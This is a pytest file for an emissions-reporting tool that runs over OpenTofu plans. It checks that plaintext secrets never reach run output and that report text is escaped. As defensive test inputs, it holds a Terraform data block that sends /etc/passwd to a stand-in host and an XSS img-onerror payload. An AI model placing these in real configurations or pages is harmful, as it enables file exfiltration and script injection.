"""A whole run of the sweep on a customer's plan, which has secrets in plain text (ADR-0067)."""

from __future__ import annotations

import json
import subprocess
from dataclasses import replace
from datetime import UTC, datetime
from pathlib import Path

import plandocs as d
import pytest

from emissiongate.config import load_settings
from emissiongate.core.factors import Factors
from emissiongate.core.ledger import Ledger
from emissiongate.core.projects import Project
from emissiongate.orchestrator import code
from emissiongate.orchestrator.machine import Machine
from emissiongate.report.render import env

HOURS = 35 * 24
WEB, TEMPLATE = "aws_autoscaling_group.web", "aws_launch_template.t"
CODE = """resource "aws_launch_template" "t" {
  instance_type = "m5.2xlarge"
}
resource "aws_autoscaling_group" "web" {
  launch_template {
    id = aws_launch_template.t.id
  }
}
"""


def _metrics(folder: Path, name: str, **changes: object) -> None:
    series = {
        "synthetic": False,
        "resource_id": name,
        "start": "2026-08-31T00:00:00Z",
        "hours": HOURS,
        "running": [6] * HOURS,
        "cpu": [0.1] * HOURS,
        "gpu": None,
        "requests": None,
    }
    (folder / "metrics").mkdir(exist_ok=True)
    text = json.dumps(series | changes)
    (folder / "metrics" / f"{name}.json").write_text(text, encoding="utf-8")


def commit(repo: Path, *names: str) -> str:
    who = ("-c", "user.name=t", "-c", "user.email=t@example.invalid")
    for args in (("init", "-q"), ("add", *names), (*who, "commit", "-qm", "code")):
        subprocess.run(["git", "-C", str(repo), *args], check=True, capture_output=True)
    out = subprocess.run(["git", "-C", str(repo), "rev-parse", "HEAD"], capture_output=True)
    return out.stdout.decode().strip()


def _run(  # type: ignore[no-untyped-def]
    tmp_path: Path, factors: Factors, monkeypatch: pytest.MonkeyPatch, more: tuple | None = None
):
    """A run in a customer's repository, on a machine without OpenTofu."""
    repo, data = tmp_path / "code", tmp_path / "data"
    repo.mkdir()
    data.mkdir()
    (repo / "main.tf").write_text(CODE + (more[2] if more else ""), encoding="utf-8")
    (repo / "secret.auto.tfvars").write_text('password = "on-the-disk-only"', encoding="utf-8")
    commit(repo, "main.tf")
    _metrics(data, "web")
    _metrics(data, "db", running=[1] * HOURS)
    monkeypatch.setenv("EG_DATA_ORIGIN", "customer")
    settings = replace(
        load_settings(tmp_path),
        data_dir=data,
        estate_dir=repo,
        runs_dir=tmp_path / "runs",
        tofu_bin="tofu-is-not-here",
    )
    old = d.template(tags={}, tags_all={}, tag_specifications=[])
    old["user_data"] = "synthetic-password-1"
    plan = tmp_path / "plan.json"
    tag = {"key": "Environment", "value": "prod", "propagate_at_launch": True}
    web = d.asg()
    web["tag"] = [*web["tag"], tag]
    doc = d.plan(
        [d.change(WEB, "no-op", web, web), d.change(TEMPLATE, "no-op", old, old)],
        configs=[d.ASG_CONFIG, d.TEMPLATE_CONFIG, *(more[1:2] if more else ())],
    )
    doc["resource_changes"] += more[:1] if more else ()
    plan.write_bytes(d.raw(doc))
    clock = lambda: datetime(2026, 10, 5, tzinfo=UTC)  # noqa: E731
    return Machine(settings, "offline", 42, "a person", clock=clock, plan=plan).run()


def test_a_customers_plan_gives_figures_without_opentofu(
    tmp_path: Path, factors: Factors, monkeypatch: pytest.MonkeyPatch
) -> None:
    """No price file and no OpenTofu: the figures are there, the cost is unknown, no fix is made,
    and every page says whose data it is."""
    result = _run(tmp_path, factors, monkeypatch)
    m = result.manifest
    assert (m.final_state, m.data_origin, m.price_source) == ("DONE", "customer", None)
    assert result.records["web"].kg_co2e_yr > 0 and result.drafts == []
    assert result.strategy.candidates
    assert any("no fix was made" in n for n in m.notes)
    report = (result.run_dir / "report.html").read_text(encoding="utf-8")
    assert "Customer data." in report and "unknown" in report and "no fix was made" in report
    assert "synthetic" not in report.lower()


def test_nothing_from_inside_the_plan_is_kept(
    tmp_path: Path, factors: Factors, monkeypatch: pytest.MonkeyPatch
) -> None:
    run_dir = _run(tmp_path, factors, monkeypatch).run_dir
    kept = [p for p in run_dir.rglob("*") if p.is_file()]
    assert len(kept) > 3
    for secret in (b"synthetic-password-1", b"on-the-disk-only"):
        assert not [p.name for p in kept if secret in p.read_bytes()]


def test_a_plan_needs_to_say_whose_data_it_is(tmp_path: Path) -> None:
    settings = replace(load_settings(tmp_path), data_origin=None)
    with pytest.raises(ValueError, match="EG_DATA_ORIGIN"):
        Machine(settings, "offline", 42, "a person", plan=tmp_path / "plan.json")


def test_code_that_the_gate_would_not_plan_is_not_planned(
    tmp_path: Path, factors: Factors, monkeypatch: pytest.MonkeyPatch
) -> None:
    """THREAT_MODEL B1: a module from the network, or a provider that would read a local file."""
    ledger = Ledger(tmp_path / "l.sqlite", "r", lambda: datetime(2026, 1, 1, tzinfo=UTC))
    for n, bad in enumerate(
        (
            'module "m" {\n  source = "git::https://example.invalid/m"\n}\n',
            'data "http" "x" {\n  url = "https://example.invalid/${file("/etc/passwd")}"\n}\n',
        )
    ):
        repo = tmp_path / f"r{n}"
        (repo / "envs").mkdir(parents=True)
        (repo / "envs" / "main.tf").write_text(CODE + bad, encoding="utf-8")
        (repo / "envs" / "note.auto.tfvars").write_text("x = 1", encoding="utf-8")
        sha = commit(repo, "envs/main.tf")
        tree = code.of_commit(repo / "envs", "HEAD", tmp_path / f"t{n}", ledger, "COLLECTING")
        assert (tree.commit, tree.directory, list(tree.files)) == (sha, "envs", ["envs/main.tf"])
        assert code.unsafe(tree, Project("envs"))
    ledger.close()


def test_a_sensitive_tag_is_in_no_file(
    tmp_path: Path, factors: Factors, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The plan marks it in `tags` and has it in clear text in `tags_all`."""
    tags = {"Environment": "prod", "Owner": "data", "Key": "synthetic-password-2"}
    values = {"instance_class": "db.r5.4xlarge", "multi_az": False, "tags": tags, "tags_all": tags}
    values["availability_zone"] = "eu-west-1a"
    db = d.change(
        "aws_db_instance.db",
        "no-op",
        values,
        values,
        before_sensitive={"tags": {"Key": True}},
        after_sensitive={"tags": {"Key": True}},
    )
    written = 'resource "aws_db_instance" "db" {\n  instance_class = "db.r5.4xlarge"\n}\n'
    result = _run(tmp_path, factors, monkeypatch, more=(db, d.config(db["address"]), written))
    assert "db" in result.records
    kept = [p for p in result.run_dir.rglob("*") if p.is_file()]
    assert not [p.name for p in kept if b"synthetic-password-2" in p.read_bytes()]


def test_the_report_shows_text_of_a_customer_as_text() -> None:
    """A tag or a `for_each` key can hold markup, and the report is a page in a browser."""
    evil = "<img src=x onerror=alert(1)>"
    page = env(True).from_string("{{ x }}").render(x=evil)
    assert "<img" not in page and "&lt;img" in page
